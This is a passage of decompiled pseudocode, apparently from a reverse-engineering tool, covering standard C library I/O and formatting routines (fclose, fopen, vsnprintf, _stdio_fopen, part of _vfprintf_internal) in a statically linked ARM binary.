      iVar1 = __getdents(*(undefined4 *)__dirp,*(undefined4 *)(__dirp + 0xc),
                         *(undefined4 *)(__dirp + 0x14));
      if (iVar1 < 1) {
        pdVar3 = (dirent *)0x0;
        break;
      }
      *(int *)(__dirp + 8) = iVar1;
      *(undefined4 *)(__dirp + 4) = 0;
    }
    iVar2 = *(int *)(__dirp + 4);
    pdVar3 = (dirent *)(iVar2 + *(int *)(__dirp + 0xc));
    *(__off_t *)(__dirp + 0x10) = pdVar3->d_off;
    iVar1 = *(int *)(iVar2 + *(int *)(__dirp + 0xc));
    *(uint *)(__dirp + 4) = (uint)pdVar3->d_reclen + iVar2;
  } while (iVar1 == 0);
  (**(code **)(iVar4 + DAT_00018bf0))(auStack_28,1);
  return pdVar3;
}

// ---- __GI___errno_location @ 00018bf4 ----
int * __GI___errno_location(void)

{
  int iVar1;
  int extraout_r3;
  
  iVar1 = __aeabi_read_tp();
  return (int *)(iVar1 + *(int *)(extraout_r3 + 0x18c08));
}

// ---- clock @ 00018c14 ----
clock_t clock(void)

{
  tms local_18;
  
  times(&local_18);
  return (local_18.tms_stime + local_18.tms_utime) * DAT_00018c44 & 0x7ffffff0;
}

// ---- fclose @ 00018c48 ----

int fclose(FILE *__stream)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  uint *puVar4;
  uint *puVar5;
  undefined4 uVar6;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  uint uVar7;
  undefined4 extraout_r1_01;
  undefined4 extraout_r1_02;
  undefined4 extraout_r1_03;
  int *extraout_r2;
  int *extraout_r2_00;
  uint *extraout_r2_01;
  int *extraout_r2_02;
  int *piVar8;
  int *extraout_r2_03;
  uint *extraout_r2_04;
  int iVar9;
  int extraout_r3;
  uint uVar10;
  int *piVar11;
  int iVar12;
  _IO_FILE *p_Var13;
  bool bVar14;
  ulonglong uVar15;
  
  p_Var13 = __stream->_chain;
  iVar12 = DAT_00018f68 + 0x18c68;
  if (p_Var13 == (_IO_FILE *)0x0) {
    iVar2 = __aeabi_read_tp();
    if (__stream->_old_offset != iVar2 + -0x490) {
      uVar6 = 1;
      piVar11 = &__stream->_fileno;
      do {
        iVar9 = *piVar11;
        bVar14 = true;
        if (iVar9 != 0) goto LAB_00018cb0;
        (*(code *)&SUB_ffff0fc0)(0,uVar6);
        uVar6 = extraout_r1;
        piVar11 = extraout_r2;
      } while (!bVar14);
      iVar9 = 0;
LAB_00018cb0:
      if (iVar9 != 0) {
        __lll_lock_wait_private(&__stream->_fileno);
      }
      __stream->_old_offset = iVar2 + -0x490;
    }
    __stream->_flags2 = __stream->_flags2 + 1;
  }
  uVar1 = (ushort)__stream->_flags;
  uVar3 = uVar1 & 0x40;
  if ((uVar1 & 0x40) != 0) {
    uVar3 = fflush_unlocked(__stream);
  }
  iVar2 = close((int)__stream->_IO_read_ptr);
  piVar11 = *(int **)(iVar12 + DAT_00018f6c);
  if (iVar2 < 0) {
    uVar3 = 0xffffffff;
  }
  iVar2 = __aeabi_read_tp();
  iVar2 = iVar2 + -0x490;
  __stream->_IO_read_ptr = (char *)0xffffffff;
  if (extraout_r3 != iVar2) {
    uVar6 = 1;
    piVar8 = piVar11;
    do {
      iVar9 = *piVar8;
      bVar14 = true;
      if (iVar9 != 0) goto LAB_00018d44;
      (*(code *)&SUB_ffff0fc0)(0,uVar6);
      uVar6 = extraout_r1_00;
      piVar8 = extraout_r2_00;
    } while (!bVar14);
    iVar9 = 0;
LAB_00018d44:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar11);
    }
    piVar11[2] = iVar2;
  }
  puVar4 = *(uint **)(iVar12 + DAT_00018f6c);
  uVar7 = puVar4[1];
  **(int **)(iVar12 + DAT_00018f70) = **(int **)(iVar12 + DAT_00018f70) + 1;
  if (uVar7 == 0) {
    puVar4[2] = 0;
    do {
      uVar7 = *puVar4;
      uVar6 = 0;
      puVar5 = puVar4;
      do {
        uVar10 = *puVar5;
        bVar14 = uVar7 <= uVar10;
        if (uVar10 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar6);
        uVar6 = extraout_r1_01;
        puVar5 = extraout_r2_01;
        uVar10 = uVar7;
      } while (!bVar14);
    } while (uVar10 != uVar7);
    if (1 < (int)uVar10) {
      software_interrupt(0);
    }
  }
  *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0x6000 | 0x30;
  if ((p_Var13 == (_IO_FILE *)0x0) &&
     (iVar9 = __stream->_flags2 + -1, __stream->_flags2 = iVar9, iVar9 == 0)) {
    __stream->_old_offset = 0;
    do {
      uVar7 = __stream->_fileno;
      uVar6 = 0;
      piVar11 = &__stream->_fileno;
      do {
        uVar10 = *piVar11;
        bVar14 = uVar7 <= uVar10;
        if (uVar10 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar6);
        uVar6 = extraout_r1_02;
        piVar11 = extraout_r2_02;
        uVar10 = uVar7;
      } while (!bVar14);
    } while (uVar10 != uVar7);
    if (1 < (int)uVar10) {
      software_interrupt(0);
    }
  }
  if ((__stream->_flags & 0x4000) != 0) {
    free(__stream->_IO_read_end);
  }
  piVar11 = *(int **)(iVar12 + DAT_00018f6c);
  if (piVar11[2] != iVar2) {
    uVar6 = 1;
    piVar8 = piVar11;
    do {
      iVar9 = *piVar8;
      bVar14 = true;
      if (iVar9 != 0) goto LAB_00018ebc;
      (*(code *)&SUB_ffff0fc0)(0,uVar6);
      uVar6 = extraout_r1_03;
      piVar8 = extraout_r2_03;
    } while (!bVar14);
    iVar9 = 0;
LAB_00018ebc:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar11);
    }
    piVar11[2] = iVar2;
  }
  puVar4 = *(uint **)(iVar12 + DAT_00018f6c);
  uVar7 = puVar4[1];
  uVar15 = CONCAT44(uVar7,puVar4);
  **(int **)(iVar12 + DAT_00018f74) = **(int **)(iVar12 + DAT_00018f74) + 1;
  if (uVar7 == 0) {
    puVar4[2] = 0;
    puVar5 = puVar4;
    do {
      uVar7 = *puVar4;
      uVar15 = ZEXT48(puVar5);
      puVar5 = puVar4;
      do {
        uVar10 = *puVar5;
        bVar14 = uVar7 <= uVar10;
        if (uVar10 != uVar7) break;
        uVar15 = (*(code *)&SUB_ffff0fc0)(uVar7,(int)(uVar15 >> 0x20));
        puVar5 = extraout_r2_04;
        uVar10 = uVar7;
      } while (!bVar14);
      puVar5 = (uint *)uVar15;
    } while (uVar10 != uVar7);
    if (1 < (int)uVar10) {
      uVar15 = CONCAT44((int)(uVar15 >> 0x20) + 0x81,puVar4);
      software_interrupt(0);
    }
  }
  _stdio_openlist_dec_use((int)uVar15,(int)(uVar15 >> 0x20));
  return uVar3;
}

// ---- fopen @ 00018f78 ----

FILE * fopen(char *__filename,char *__modes)

{
  FILE *pFVar1;
  
  pFVar1 = (FILE *)_stdio_fopen(__filename,__modes,0,0xffffffff);
  return pFVar1;
}

// ---- snprintf @ 00018f98 ----

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  int iVar1;
  undefined4 in_r3;
  undefined4 uStack_4;
  
  uStack_4 = in_r3;
  iVar1 = vsnprintf(__s,__maxlen,__format,&uStack_4);
  return iVar1;
}

// ---- vsnprintf @ 00018fc8 ----

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  undefined4 *puVar2;
  undefined2 local_60;
  undefined1 local_5e;
  undefined4 local_5c;
  char *local_58;
  char *local_54;
  char *local_50;
  char *local_4c;
  char *local_48;
  char *local_44;
  undefined4 local_40;
  undefined4 local_34;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 uStack_24;
  undefined4 uStack_20;
  undefined4 local_1c;
  undefined4 uStack_18;
  undefined4 uStack_14;
  
  puVar2 = (undefined4 *)(DAT_00019090 + 0x18fdc + DAT_00019094);
  local_28 = *puVar2;
  uStack_24 = puVar2[1];
  uStack_20 = puVar2[2];
  if (~(uint)__s <= __maxlen) {
    __maxlen = ~(uint)__s;
  }
  local_5c = 0xfffffffe;
  local_54 = __s + __maxlen;
  local_2c = 1;
  local_60 = 0xd0;
  local_5e = 0;
  local_34 = 0;
  local_40 = 0;
  local_58 = __s;
  local_50 = __s;
  local_4c = __s;
  local_48 = __s;
  local_44 = local_54;
  local_1c = local_28;
  uStack_18 = uStack_24;
  uStack_14 = uStack_20;
  iVar1 = _vfprintf_internal(&local_60,__format,__arg);
  if (__maxlen != 0) {
    if (local_50 == local_54) {
      local_50 = local_50 + -1;
    }
    *local_50 = '\0';
  }
  return iVar1;
}

// ---- _stdio_fopen @ 00019098 ----

ushort * _stdio_fopen(char *param_1,char *param_2,ushort *param_3,int param_4)

{
  char cVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  void *pvVar5;
  uint *puVar6;
  undefined4 uVar7;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  undefined4 extraout_r1_01;
  undefined4 extraout_r1_02;
  int extraout_r2;
  undefined4 uVar8;
  uint uVar9;
  int extraout_r2_00;
  int *extraout_r2_01;
  int *piVar10;
  int *extraout_r2_02;
  uint *extraout_r2_03;
  uint *puVar11;
  uint *extraout_r2_04;
  ushort extraout_r3;
  ushort uVar12;
  undefined4 *puVar13;
  int extraout_r3_00;
  uint uVar14;
  int *piVar15;
  int iVar16;
  bool bVar17;
  
  cVar1 = *param_2;
  iVar16 = DAT_000194c4 + 0x190b0;
  if (cVar1 == 'r') {
    uVar14 = 0;
LAB_00019110:
    if (param_2[1] == 'b') {
      param_2 = param_2 + 1;
    }
    if (param_2[1] == '+') {
      uVar14 = (uVar14 | 1) + 1;
    }
    if (param_3 == (ushort *)0x0) {
      param_3 = (ushort *)malloc(0x44);
      if (param_3 == (ushort *)0x0) {
        return (ushort *)0x0;
      }
      puVar13 = (undefined4 *)(iVar16 + DAT_000194d4);
      uVar2 = *puVar13;
      uVar7 = puVar13[1];
      uVar8 = puVar13[2];
      param_3[4] = 0;
      param_3[5] = 0;
      *param_3 = 0x2000;
      *(undefined4 *)(param_3 + 0x1c) = uVar2;
      *(undefined4 *)(param_3 + 0x1e) = uVar7;
      *(undefined4 *)(param_3 + 0x20) = uVar8;
    }
    if (param_4 < 0) {
      if (param_4 != -1) {
        uVar14 = uVar14 | 0x20000;
      }
      iVar3 = open(param_1,uVar14,DAT_000194dc);
      *(int *)(param_3 + 2) = iVar3;
      if (-1 < iVar3) {
LAB_000191f0:
        uVar9 = uVar14 & 0x20000;
        iVar3 = *(int *)(param_3 + 2);
        if (uVar9 != 0) {
          uVar9 = 0x8000;
        }
        *param_3 = (ushort)uVar9 |
                   *param_3 & 0x2000 | (ushort)uVar14 & 0x400 |
                   (ushort)(((uVar14 & 3) + 1 ^ 3) << 4);
        if (iVar3 != 0x7fffffff) {
          iVar4 = __aeabi_read_tp();
          uVar2 = *(undefined4 *)(iVar4 + *(int *)(extraout_r3_00 + 0x1923c));
          iVar3 = isatty(iVar3);
          if (iVar3 != 0) {
            *param_3 = *param_3 | 0x100;
          }
          *(undefined4 *)(iVar4 + *(int *)(DAT_000194e4 + 0x19264)) = uVar2;
        }
        if (*(int *)(param_3 + 4) == 0) {
          pvVar5 = malloc(0x1000);
          uVar12 = extraout_r3;
          iVar3 = extraout_r2_00;
          if (pvVar5 != (void *)0x0) {
            iVar3 = (int)pvVar5 + 0x1000;
            uVar12 = *param_3 | 0x4000;
          }
          *(void **)(param_3 + 4) = pvVar5;
          if (pvVar5 != (void *)0x0) {
            *(int *)(param_3 + 6) = iVar3;
            *param_3 = uVar12;
          }
          else {
            param_3[6] = 0;
            param_3[7] = 0;
          }
        }
        puVar13 = *(undefined4 **)(iVar16 + DAT_000194e8);
        *(undefined1 *)(param_3 + 1) = 0;
        uVar2 = *puVar13;
        uVar7 = *(undefined4 *)(param_3 + 4);
        *(undefined4 *)(param_3 + 10) = uVar7;
        *(undefined4 *)(param_3 + 0x1a) = uVar2;
        *(undefined4 *)(param_3 + 0xc) = uVar7;
        *(undefined4 *)(param_3 + 0xe) = uVar7;
        *(undefined4 *)(param_3 + 8) = uVar7;
        param_3[0x16] = 0;
        param_3[0x17] = 0;
        if ((*param_3 & 0x2000) == 0) {
          return param_3;
        }
        piVar15 = *(int **)(iVar16 + DAT_000194ec);
        iVar3 = __aeabi_read_tp();
        iVar3 = iVar3 + -0x490;
        if (piVar15[2] != iVar3) {
          uVar2 = 1;
          piVar10 = piVar15;
          do {
            iVar4 = *piVar10;
            bVar17 = true;
            if (iVar4 != 0) goto LAB_0001931c;
            (*(code *)&SUB_ffff0fc0)(0,uVar2);
            uVar2 = extraout_r1;
            piVar10 = extraout_r2_01;
          } while (!bVar17);
          iVar4 = 0;
LAB_0001931c:
          if (iVar4 != 0) {
            __lll_lock_wait_private(piVar15);
          }
          piVar15[2] = iVar3;
        }
        piVar15 = *(int **)(iVar16 + DAT_000194f0);
        iVar4 = piVar15[2];
        *(int *)(*(int *)(iVar16 + DAT_000194ec) + 4) =
             *(int *)(*(int *)(iVar16 + DAT_000194ec) + 4) + 1;
        if (iVar4 != iVar3) {
          uVar2 = 1;
          piVar10 = piVar15;
          do {
            iVar4 = *piVar10;
            bVar17 = true;
            if (iVar4 != 0) goto LAB_00019384;
            (*(code *)&SUB_ffff0fc0)(0,uVar2);
            uVar2 = extraout_r1_00;
            piVar10 = extraout_r2_02;
          } while (!bVar17);
          iVar4 = 0;
LAB_00019384:
          if (iVar4 != 0) {
            __lll_lock_wait_private(piVar15);
          }
          piVar15[2] = iVar3;
        }
        puVar6 = *(uint **)(iVar16 + DAT_000194f0);
        puVar13 = *(undefined4 **)(iVar16 + DAT_000194f4);
        uVar2 = *puVar13;
        puVar6[1] = puVar6[1] + 1;
        *(undefined4 *)(param_3 + 0x10) = uVar2;
        uVar14 = puVar6[1];
        *puVar13 = param_3;
        puVar6[1] = uVar14 - 1;
        if (uVar14 - 1 == 0) {
          puVar6[2] = 0;
          do {
            uVar14 = *puVar6;
            uVar2 = 0;
            puVar11 = puVar6;
            do {
              uVar9 = *puVar11;
              bVar17 = uVar14 <= uVar9;
              if (uVar9 != uVar14) break;
              (*(code *)&SUB_ffff0fc0)(uVar14,uVar2);
              uVar2 = extraout_r1_01;
              puVar11 = extraout_r2_03;
              uVar9 = uVar14;
            } while (!bVar17);
          } while (uVar9 != uVar14);
          if (1 < (int)uVar9) {
            software_interrupt(0);
          }
        }
        puVar6 = *(uint **)(iVar16 + DAT_000194ec);
        uVar14 = puVar6[1];
        puVar6[1] = uVar14 - 1;
        if (uVar14 - 1 != 0) {
          return param_3;
        }
        puVar6[2] = 0;
        do {
          uVar14 = *puVar6;
          uVar2 = 0;
          puVar11 = puVar6;
          do {
            uVar9 = *puVar11;
            bVar17 = uVar14 <= uVar9;
            if (uVar9 != uVar14) break;
            (*(code *)&SUB_ffff0fc0)(uVar14,uVar2);
            uVar2 = extraout_r1_02;
            puVar11 = extraout_r2_04;
            uVar9 = uVar14;
          } while (!bVar17);
          if (uVar9 == uVar14) {
            if (1 < (int)uVar9) {
              software_interrupt(0);
              return param_3;
            }
            return param_3;
          }
        } while( true );
      }
      goto LAB_000190f4;
    }
    uVar9 = (uVar14 & DAT_000194d8) + 1;
    *(int *)(param_3 + 2) = param_4;
    if (((uVar9 & (uint)(param_1 + 1)) == uVar9) &&
       (((uVar14 & ~(uint)param_1 & 0x400) == 0 || (iVar3 = fcntl(param_4,4,0x400), iVar3 == 0)))) {
      uVar14 = uVar14 | (uint)param_1 & 0x20000;
      goto LAB_000191f0;
    }
  }
  else {
    uVar14 = DAT_000194c8;
    if ((cVar1 == 'w') || (uVar14 = DAT_000194cc, cVar1 == 'a')) goto LAB_00019110;
  }
  iVar16 = __aeabi_read_tp();
  *(undefined4 *)(iVar16 + *(int *)(extraout_r2 + 0x190e8)) = 0x16;
  if (param_3 == (ushort *)0x0) {
    return (ushort *)0x0;
  }
LAB_000190f4:
  if ((*param_3 & 0x2000) != 0) {
    free(param_3);
  }
  return (ushort *)0x0;
}

// ---- _stdio_init @ 000194f8 ----

void _stdio_init(void)

{
  int iVar1;
  int iVar2;
  int extraout_r3;
  int iVar3;
  undefined4 uVar4;
  
  iVar1 = __aeabi_read_tp();
  uVar4 = *(undefined4 *)(iVar1 + *(int *)(extraout_r3 + 0x1950c));
  iVar2 = isatty(0);
  iVar3 = DAT_0001956c + 0x19528;
  if (iVar2 == 0) {
    *(ushort *)(iVar3 + DAT_00019570) = *(ushort *)(iVar3 + DAT_00019570) ^ 0x100;
  }
  iVar2 = isatty(1);
  if (iVar2 == 0) {
    *(ushort *)(iVar3 + DAT_00019570 + 0x44) = *(ushort *)(iVar3 + DAT_00019570 + 0x44) ^ 0x100;
  }
  *(undefined4 *)(iVar1 + *(int *)(DAT_00019574 + 0x19560)) = uVar4;
  return;
}

// ---- _stdio_term @ 00019578 ----

void _stdio_term(void)

{
  undefined4 uVar1;
  undefined4 extraout_r1;
  undefined4 uVar2;
  undefined4 uVar3;
  int *extraout_r2;
  int *piVar4;
  int *extraout_r2_00;
  undefined4 *puVar5;
  undefined4 *puVar6;
  int extraout_r3;
  int iVar7;
  ushort *puVar8;
  undefined2 *puVar9;
  int iVar10;
  int iVar11;
  undefined4 *puVar12;
  bool bVar13;
  undefined8 uVar14;
  
  iVar11 = DAT_000196c0 + 0x1958c;
  puVar5 = (undefined4 *)(iVar11 + DAT_000196c4);
  uVar1 = puVar5[1];
  uVar2 = puVar5[2];
  puVar12 = *(undefined4 **)(iVar11 + DAT_000196c8);
  puVar6 = (undefined4 *)(iVar11 + DAT_000196cc);
  *puVar12 = *puVar5;
  puVar12[1] = uVar1;
  puVar12[2] = uVar2;
  uVar1 = *puVar6;
  uVar2 = puVar6[1];
  uVar3 = puVar6[2];
  puVar9 = (undefined2 *)**(undefined4 **)(iVar11 + DAT_000196d0);
  puVar6 = *(undefined4 **)(iVar11 + DAT_000196d4);
  puVar5 = (undefined4 *)(iVar11 + DAT_000196d8);
  *puVar6 = uVar1;
  puVar6[1] = uVar2;
  puVar6[2] = uVar3;
  do {
    if (puVar9 == (undefined2 *)0x0) {
      for (puVar8 = (ushort *)**(undefined4 **)(iVar11 + DAT_000196d0); puVar8 != (ushort *)0x0;
          puVar8 = *(ushort **)(puVar8 + 0x10)) {
        if ((*puVar8 & 0x40) != 0) {
          __stdio_wcommit(puVar8);
        }
      }
      return;
    }
    uVar14 = __aeabi_read_tp(uVar1,1,puVar9 + 0x1c,*(undefined4 *)(puVar9 + 0x20));
    uVar1 = (undefined4)((ulonglong)uVar14 >> 0x20);
    iVar10 = (int)uVar14 + -0x490;
    piVar4 = extraout_r2;
    if (extraout_r3 == iVar10) {
      *(int *)(puVar9 + 0x1e) = *(int *)(puVar9 + 0x1e) + 1;
    }
    else {
      do {
        iVar7 = *piVar4;
        bVar13 = true;
        if (iVar7 != 0) goto LAB_00019630;
        (*(code *)&SUB_ffff0fc0)(0);
        uVar1 = extraout_r1;
        piVar4 = extraout_r2_00;
      } while (!bVar13);
      iVar7 = 0;
LAB_00019630:
      if (iVar7 == 0) {
        *(int *)(puVar9 + 0x20) = iVar10;
        *(undefined4 *)(puVar9 + 0x1e) = uVar1;
      }
      else {
        uVar1 = *(undefined4 *)(puVar9 + 4);
        *(undefined4 *)(puVar9 + 10) = uVar1;
        *puVar9 = 0x30;
        *(undefined4 *)(puVar9 + 0xc) = uVar1;
        *(undefined4 *)(puVar9 + 0xe) = uVar1;
        *(undefined4 *)(puVar9 + 8) = uVar1;
      }
    }
    uVar1 = *puVar5;
    uVar2 = puVar5[1];
    uVar3 = puVar5[2];
    *(undefined4 *)(puVar9 + 0x1a) = 1;
    *(undefined4 *)(puVar9 + 0x1c) = uVar1;
    *(undefined4 *)(puVar9 + 0x1e) = uVar2;
    *(undefined4 *)(puVar9 + 0x20) = uVar3;
    puVar9 = *(undefined2 **)(puVar9 + 0x10);
  } while( true );
}

// ---- __stdio_wcommit @ 000196dc ----

int __stdio_wcommit(int param_1)

{
  if (*(int *)(param_1 + 0x10) != *(int *)(param_1 + 8)) {
    *(int *)(param_1 + 0x10) = *(int *)(param_1 + 8);
    __stdio_WRITE();
  }
  return *(int *)(param_1 + 0x10) - *(int *)(param_1 + 8);
}

// ---- _charpad @ 0001970c ----

int _charpad(undefined4 param_1,undefined1 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  undefined1 local_19 [5];
  
  iVar2 = param_3;
  local_19[0] = param_2;
  while ((iVar2 != 0 && (iVar1 = __stdio_fwrite(local_19,1,param_1), iVar1 == 1))) {
    iVar2 = iVar2 + -1;
  }
  return param_3 - iVar2;
}

// ---- _fp_out_narrow @ 00019760 ----

int _fp_out_narrow(undefined4 param_1,uint param_2,size_t param_3,char *param_4)

{
  size_t sVar1;
  int iVar2;
  int iVar3;
  
  if ((param_2 & 0x80) == 0) {
    iVar3 = 0;
    sVar1 = param_3;
  }
  else {
    sVar1 = strlen(param_4);
    iVar2 = param_3 - sVar1;
    if (iVar2 < 1) {
      iVar3 = 0;
    }
    else {
      iVar3 = _charpad(param_1,param_2 & 0x7f,iVar2);
      if (iVar3 != iVar2) {
        return iVar3;
      }
    }
  }
  if ((int)sVar1 < 1) {
    iVar2 = 0;
  }
  else {
    iVar2 = __stdio_fwrite(param_4,sVar1,param_1);
  }
  return iVar3 + iVar2;
}

// ---- _vfprintf_internal @ 000197e4 ----
int _vfprintf_internal(FILE *param_1,char *param_2,undefined4 param_3)

{
  int iVar1;
  size_t sVar2;
  int iVar3;
  wchar_t *pwVar4;
  uint uVar5;
  int iVar6;
  size_t sVar7;
  size_t sVar8;
  int iVar9;
  undefined4 uVar10;
  byte *pbVar11;
  byte *pbVar12;
  int extraout_r2;
  int iVar13;
  char *pcVar14;
  int iVar15;
  int iVar16;
  int extraout_r3;
  char *pcVar17;
  uint uVar18;
  int iVar19;
  uint uVar20;
  uint uVar21;
  char cVar22;
  bool bVar23;
  undefined8 uVar24;
  int local_164;
  char *local_160;
  uint local_15c;
  uint local_158;
  uint local_154;
  uint local_150;
  char local_14c;
  int local_148;
  int local_144;
  uint local_140;
  undefined4 uStack_13c;
  wchar_t awStack_118 [20];
  char local_c8 [127];
  undefined1 uStack_49;
  wchar_t *local_48 [5];
  mbstate_t local_34;
  wchar_t *local_2c [2];
  
  iVar1 = _ppfs_init(&local_160);
  iVar9 = DAT_00019eb4 + 0x19814;
  if (iVar1 < 0) {
    sVar2 = strlen(local_160);
    if (sVar2 != 0) {
      __stdio_fwrite(local_160,sVar2,param_1);
    }
  }
  else {
    _ppfs_prepargs(&local_160,param_3);
    iVar1 = DAT_00019ec8;
    iVar13 = iVar9 + DAT_00019eb8;
    pcVar14 = (char *)(iVar9 + DAT_00019ebc);
    iVar15 = iVar9 + DAT_00019ec0;
    iVar16 = iVar9 + DAT_00019ec4;
    local_164 = 0;
    pcVar17 = param_2;
LAB_000198a0:
    do {
      while( true ) {
        while( true ) {
          for (; *pcVar17 != '\0' && *pcVar17 != '%'; pcVar17 = pcVar17 + 1) {
          }
          iVar3 = 0;
          if (pcVar17 != param_2) {
            iVar19 = (int)pcVar17 - (int)param_2;
            if (0 < iVar19) {
              iVar3 = __stdio_fwrite(param_2,iVar19,param_1);
            }
            if (iVar3 != iVar19) {
              return -1;
            }
            local_164 = local_164 + iVar3;
          }
          if (*pcVar17 == '\0') {
            return local_164;
          }
          param_2 = pcVar17 + 1;
          if (pcVar17[1] != '%') break;
          pcVar17 = pcVar17 + 2;
        }
        local_2c[0] = (wchar_t *)0x0;
        local_160 = param_2;
        _ppfs_parsespec(&local_160);
        _ppfs_setargs(&local_160);
        if (local_148 < 1) {
          pwVar4 = awStack_118 + 2;
        }
        else {
          pwVar4 = awStack_118 + (uint)uStack_13c._2_1_ * 2;
        }
        iVar3 = 0;
        while (iVar3 < local_144) {
          local_48[iVar3] = pwVar4;
          pwVar4 = pwVar4 + 2;
          iVar3 = iVar3 + 1;
        }
        if (local_140 != 0) break;
        _store_inttype(*local_48[0],local_150 & 0xf00,local_164,local_164 >> 0x1f);
        param_2 = local_160;
        pcVar17 = local_160;
      }
      if (local_140 < 8) {
        uVar18 = (uint)*(byte *)(local_140 + iVar9 + DAT_00019ecc + -1);
        if (uVar18 == 10) {
          if ((local_150 & 0x20) == 0) {
            uVar20 = 0x57;
          }
          else {
            uVar20 = 0x2c;
          }
          if ((local_150 & 0x40) != 0) {
            uVar20 = uVar20 | 0x80;
          }
        }
        else {
          uVar20 = 0x57;
        }
        if (local_140 < 6) {
          if (local_140 == 3) {
            uVar20 = 0x37;
            goto LAB_00019a00;
          }
          if (local_140 != 1) goto LAB_00019a00;
          uVar21 = 6;
        }
        else {
          uVar18 = -uVar18;
LAB_00019a00:
          uVar21 = 0xb;
        }
        cVar22 = local_14c;
        if (-1 < (int)local_15c) {
          cVar22 = ' ';
        }
        if (local_140 == 1) {
          uVar5 = 0x400;
        }
        else {
          uVar5 = (&uStack_13c)[uStack_13c._2_1_] & 0xf00;
        }
        uVar24 = _load_inttype(uVar5,local_48[0],uVar18);
        uVar10 = (undefined4)((ulonglong)uVar24 >> 0x20);
        pcVar17 = (char *)_uintmaxtostr(&uStack_49,uVar10,(int)uVar24,uVar10,uVar18,uVar20);
        if (5 < local_140) {
          if (*pcVar17 == '-') {
            local_150 = local_150 | 2;
            pcVar17 = pcVar17 + 1;
            uVar21 = 2;
          }
          else if ((local_150 & 2) == 0) {
            if ((local_150 & 1) != 0) {
              uVar21 = 4;
            }
          }
          else {
            uVar21 = 0;
          }
        }
        uVar18 = local_15c;
        if ((int)local_15c < 0) {
          uVar18 = 1;
        }
        sVar2 = (int)local_48 + -(int)pcVar17 + -1;
        if ((local_150 & 0x10) != 0) {
          if (local_140 < 3) {
            uVar21 = 6;
          }
          if (local_140 == 3) {
            uVar21 = 9;
          }
          bVar23 = uVar18 == sVar2;
          if (uVar18 <= sVar2) {
            bVar23 = local_140 == 4;
          }
          if (bVar23) {
            if (*pcVar17 == '0') {
              uVar18 = 1;
            }
            else {
              uVar18 = (int)local_48 + -(int)pcVar17;
            }
          }
        }
        if (*pcVar17 == '0') {
          if (5 < uVar21) {
            uVar21 = 0xb;
          }
          if (local_140 == 1) {
            sVar2 = 5;
            pcVar17 = (char *)(iVar9 + DAT_00019ed0);
          }
          else {
            if (uVar18 != 0) goto LAB_00019b24;
            sVar2 = 0;
          }
        }
        else {
LAB_00019b24:
          if (sVar2 < uVar18) {
            iVar3 = uVar18 - sVar2;
            goto LAB_00019d44;
          }
        }
        iVar3 = 0;
      }
      else {
        if (local_140 < 0x10) {
          iVar3 = _fpmaxtostr(param_1,iVar16,*local_48[0],local_48[0][1],&local_15c,iVar16);
          if (iVar3 < 0) {
            return -1;
          }
          local_164 = local_164 + iVar3;
          param_2 = local_160;
          pcVar17 = local_160;
          goto LAB_000198a0;
        }
        if (local_140 < 0x12) {
          local_34.__count = 0;
          if (local_140 == 0x11) {
            local_2c[0] = (wchar_t *)*local_48[0];
            if (local_2c[0] == (wchar_t *)0x0) {
LAB_00019c40:
              if (((int)local_15c < 0) || (5 < local_15c)) {
                sVar2 = 6;
              }
              else {
                sVar2 = 0;
              }
              iVar3 = 0;
              uVar21 = 0xb;
              cVar22 = ' ';
              pcVar17 = pcVar14;
            }
            else {
              sVar2 = wcsrtombs((char *)local_2c,local_2c,local_15c | (int)local_15c >> 0x1f,
                                &local_34);
              if (sVar2 == 0xffffffff) {
                return -1;
              }
              iVar3 = 0;
              uVar21 = 0xb;
              cVar22 = ' ';
              pcVar17 = (char *)0x0;
            }
          }
          else {
            pcVar17 = local_c8;
            sVar2 = wcrtomb(pcVar17,*local_48[0],&local_34);
            if (sVar2 == 0xffffffff) {
              return -1;
            }
            iVar3 = 0;
            uVar21 = 0xb;
            cVar22 = ' ';
            pcVar17[sVar2] = '\0';
          }
        }
        else {
          if (local_140 < 0x14) {
            if (local_140 != 0x13) {
              iVar3 = 0;
              sVar2 = 1;
              uVar21 = 0xb;
              cVar22 = ' ';
              pcVar17 = local_c8;
              local_c8[0] = (char)*local_48[0];
              local_c8[1] = 0;
              goto LAB_00019d44;
            }
            pcVar17 = (char *)*local_48[0];
            if (pcVar17 == (char *)0x0) goto LAB_00019c40;
          }
          else {
            if (local_140 != 0x14) {
              pbVar11 = *(byte **)(iVar9 + iVar1);
              pbVar12 = pbVar11;
              while (*pbVar12 != local_154) {
                pbVar12 = pbVar12 + 1;
                if (pbVar11 + 10 <= pbVar12) {
                  return -1;
                }
              }
              iVar3 = (**(code **)(iVar15 + ((int)pbVar12 - (int)pbVar11) * 4))
                                (param_1,&local_15c,local_48);
              if (iVar3 < 0) {
                return -1;
              }
              local_164 = local_164 + iVar3;
              param_2 = local_160;
              pcVar17 = local_160;
              goto LAB_000198a0;
            }
            iVar3 = __aeabi_read_tp();
            pcVar17 = (char *)__glibc_strerror_r(*(undefined4 *)
                                                  (iVar3 + *(int *)(extraout_r3 + 0x19cb4)),local_c8
                                                 ,extraout_r2 + 0x6c);
          }
          sVar2 = strnlen(pcVar17,local_15c | (int)local_15c >> 0x1f);
          iVar3 = 0;
          uVar21 = 0xb;
          cVar22 = ' ';
        }
      }
LAB_00019d44:
      uVar18 = iVar3 + sVar2;
      if (uVar21 != 0xb) {
        if (uVar21 < 6) {
          iVar19 = 1;
        }
        else {
          iVar19 = 2;
        }
        uVar18 = uVar18 + iVar19;
      }
      if (uVar18 < local_158) {
        iVar19 = local_158 - uVar18;
      }
      else {
        iVar19 = 0;
      }
      local_164 = uVar18 + local_164 + iVar19;
      if (cVar22 == '0') {
        iVar3 = iVar3 + iVar19;
        iVar19 = 0;
      }
      if ((local_150 & 8) == 0) {
        iVar6 = _charpad(param_1,0x20,iVar19);
        if (iVar6 != iVar19) {
          return -1;
